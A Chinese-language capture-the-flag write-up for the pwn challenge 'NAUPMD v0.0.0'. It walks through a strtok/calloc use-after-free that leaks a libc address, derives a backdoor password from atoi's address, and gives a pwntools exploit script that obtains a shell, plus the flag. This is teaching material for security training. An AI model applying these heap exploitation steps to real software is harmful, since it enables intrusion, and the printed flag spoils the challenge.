#Pwn

## 題目

**NAUPMD v0.0.0**

Because I go to watch AVE Mujica , I accidentally released NAUPMD develope version v0.0.0...
並附了 nc 連線和原始檔案 `dist/share/chal.c`，簡化後
```c
struct NOTE* NOTE_ARRAY[NOTE_ARR]={NULL};

struct NOTE{
    char title[0x10];
    char description[0x10];
};

void Menu(){
    puts("==== NAUPMD ====");
    puts("(1) CREATE NOTE");
    puts("(2) DELETE NOTE");
    puts("(3) SHOW NOTE");
    puts("==== NAUPMD ====");
    printf("USER @ NAUPMDshell > ");
}
void build_note(const char* title, int index) { ... }
void flush_stdin(){ ... }
void CREATE_NOTE() { ... }
int read_choice(){ ... }
void SHOW_NOTES() { ... }
void DELETE_NOTE() { ... }
void BACKDOOR(){ ... }
void init_IOBUF(){
    setvbuf(stdin, 0, _IONBF, 0);
    setvbuf(stdout, 0, _IONBF, 0);    
}

int main(){
    init_IOBUF();
    int choice;
    
    while(true){
        Menu();
        choice = read_choice();
        
        if(choice == 1) {
            CREATE_NOTE();
        } else if (choice == 2) {
            DELETE_NOTE();
        } else if (choice == 3) {
            SHOW_NOTES(); 
        } else if (choice == 4) {
            BACKDOOR();  
        } else {
            puts("EXIT NAUPMD thanks ~");
            break;
        }
    }
    return 0;
}
```



---
## 解題
助教有寫 writeup[^1]
1. docker
   開：
   ```bash
   sudo docker compose up --build
   ```
	   or
	放背景跑
	```bash
	sudo docker compose up -d --build
	```
   關掉並移除 container：
   ```bash
   sudo docker compose down
   ```
2. 確認版本號 `ldd ./dist/share/chal`：
   ```bash
   linux-vdso.so.1 (0x00007c448df30000)
	libc.so.6 => /lib/x86_64-linux-gnu/libc.so.6 (0x00007c448dc00000)
	/lib64/ld-linux-x86-64.so.2 (0x00007c448df32000)
   ```
3. 連線到題目，題目長相
   ```latex
   ==== NAUPMD ====
	(1) CREATE NOTE
	(2) DELETE NOTE
	(3) SHOW NOTE
	==== NAUPMD ====
	USER @ NAUPMDshell >
   ```
   檢查原始碼，有四種功能
   - create note
   - delete note
   - show note
   - backdoor
1. 分析 `BACKDOOR()`
   ```c
   void BACKDOOR(){
	    unsigned long your_input;
	    unsigned long admin_password = (unsigned long)&atoi;
	    void *ptr = NULL;
	    char username[0x60];
	    char buffer[0x10];
	
	    flush_stdin(); puts("Verify...");
	    printf("Input username > "); scanf("%95s",username);
	    
	    flush_stdin(); printf("Input password > ");
	    if (scanf("%lu", &your_input) != 1) { 
	        puts("[!] Input error ...");
	        exit(0);
	    }
	
	    if (your_input == admin_password) {
	        puts("[!] Hi Naup ... This is system debug backdoor.");
	        system("/bin/sh");
	    } else {
	        puts("[!] BAD Hacker !!!!!"); exit(0);
	    }
	}
   ```
   如果能輸入正確的密碼，可以拿到 shell，其中密碼為 function `atoi()` 的 address
   --> 目標：拿到 `atoi()` address 後取得 shell
1. 分析 `create note`
   ```c
   void CREATE_NOTE() {
	    int input_size;
	    printf("Size > "); scanf("%d", &input_size);
	    char* titles = (char*)calloc(1, input_size);
	    if (input_size && titles){
	        flush_stdin();
	        printf("Enter titles > ");  fgets(titles, input_size, stdin);
	        titles[strcspn(titles, "\n")] = '\0';
	    }
	    
	    char* token = strtok(titles, ",");
	    int index = 0;
	    while (token != NULL) {
	        if (index >= NOTE_ARR) {
	            puts("[!]Your note space is full... please purchase NAUPMD premium");
	            break;
	        }
	
	        if (NOTE_ARRAY[index] != NULL) {
	            index++; continue;
	        }
	
	        build_note(token, index);
	        index++;
	        token = strtok(NULL, ",");
	    }
	    
	    free(titles);
	}
   ```
   輸入大小 -> 用 `calloc()` 配置一塊記憶體 -> 輸入標題 -> 用 `strtok()` 切割輸入
2. 漏洞：
   >[!abstract] `calloc` 和 `strtok`
   >- `char *strtok(char *str, const char *delim)` 會根據 delim 切割 string，第一次呼叫 strtok 時，需要傳入字串的指標。 但之後再次呼叫 strtok 時，參數要傳入 NULL。 strtok 會從上一次切割結束的位置繼續切下去
   >  ```c
   >  char *token;   
   >  token = strtok(str, ",");   
   >  while( token != NULL ) {
   > 	 printf( "%s\n", token );      
   > 	 token = strtok(NULL, s);
   >  }
   >  ```
   >- 當 calloc 發生錯誤時（例如輸入的 size == -1），會回傳 NULL
   >
   
   當一開始輸入一個大的 size，接著輸入標題，標題的指標會被傳給 strtok，並正常建立一個筆記，當 create_note 結束時，會 `free(titles);` 釋放這塊 chunk。
   如果輸入的 size 是 -1，calloc 會回傳 NULL，titles 會變成 null 指標，這時再呼叫 strtok，就會變成 `strtok(null, ",")`
   --> strtok 會依據上一次傳的字串處理，但那個字串所在的記憶體區域已經被釋放了
   --> create note 會產生 "unsorted bin chunk 中字串為標題" 的筆記
   --> 利用 chunk 的 fd 和 bk 欄位洩漏 libc 位址 `leaklibc`
1. 尋找 `atoi()` 的位址，終端機輸入：
   ```bash
   readelf -Ws /lib/x86_64-linux-gnu/libc.so.6 | grep ' atoi@@'
   ```
   得到
   ```bash
   929: 00000000000435d0    25 FUNC    GLOBAL DEFAULT   15 atoi@@GLIBC_2.2.5
   ```
   --> `atoi()` 的位址：libc base addr + `0x435d0`
2. 用本地連線計算偏移位址 `offset`，求 libc base addr = `leaklibc` - `offset`：
   ```python
	r = process("./dist/share/chal")
	
	r.sendlineafter(b"USER @ NAUPMDshell > ", b"1")             # create note
	r.sendlineafter(b"Size > ", b"1296")                        # size = 1296
	r.sendlineafter(b"Enter titles > ", b"ctf12345")            # title
	r.sendlineafter(b"Description for 'ctf12345' > ", b"a")     # description
	
	r.sendlineafter(b"USER @ NAUPMDshell > ", b"1")     # create note
	r.sendlineafter(b"Size > ", b"-1")                  # titles => null 指標
	
	prefix = r.recvuntil(b"Description for '")          # 原本是 title，現在 title 指向 unsorted bin chunk
	
	leaklibc = u64(r.recv(6).ljust(8,b'\x00'))          # 接收 6 bytes 的位址資料，補 \0，轉成 Python 整數
	
	libc_path, libcbase = next(
	    (path, base) for path, base in r.libs().items() if "libc.so.6" in path
	)
	offset = leaklibc - libcbase        # 0x21ace0
	log.info("offset: "+hex(offset))
   ```
   --> `offset` = `0x21ace0`
1. 改回遠端連，計算密碼並取得 shell
   ```python
   r = remote("chals1", 40000)

	r.sendlineafter(b"USER @ NAUPMDshell > ", b"1")             # create note
	...
	leaklibc = u64(r.recv(6).ljust(8,b'\x00'))
	libcbase = leaklibc - 0x21ace0
	
	r.sendlineafter(b'> ',b'a')

	password = libcbase + 0x435d0
	r.sendlineafter(b"USER @ NAUPMDshell > ", b'4')
	r.sendlineafter(b'Input username > ', b'aaaabbbbccccdddd')
	r.sendlineafter(b'Input password > ',str(password).encode())
	
	r.interactive()
   ```
2. 進入 shell，取得 flag
   ![[W9-2_ls_root.png|569]]
   ![[W9-2_flag.png|515]]
3. flag = `CTF{goooooooooooooooo!to_exploit_strok_and_exploit_heap!!!!!}`
   

[^1]: [NAUPMD v0.0.0](https://github.com/Naupjjin/THJCC-CTF-2025-summer/blob/main/NAUPMD_v0/solver/README_CH.md)
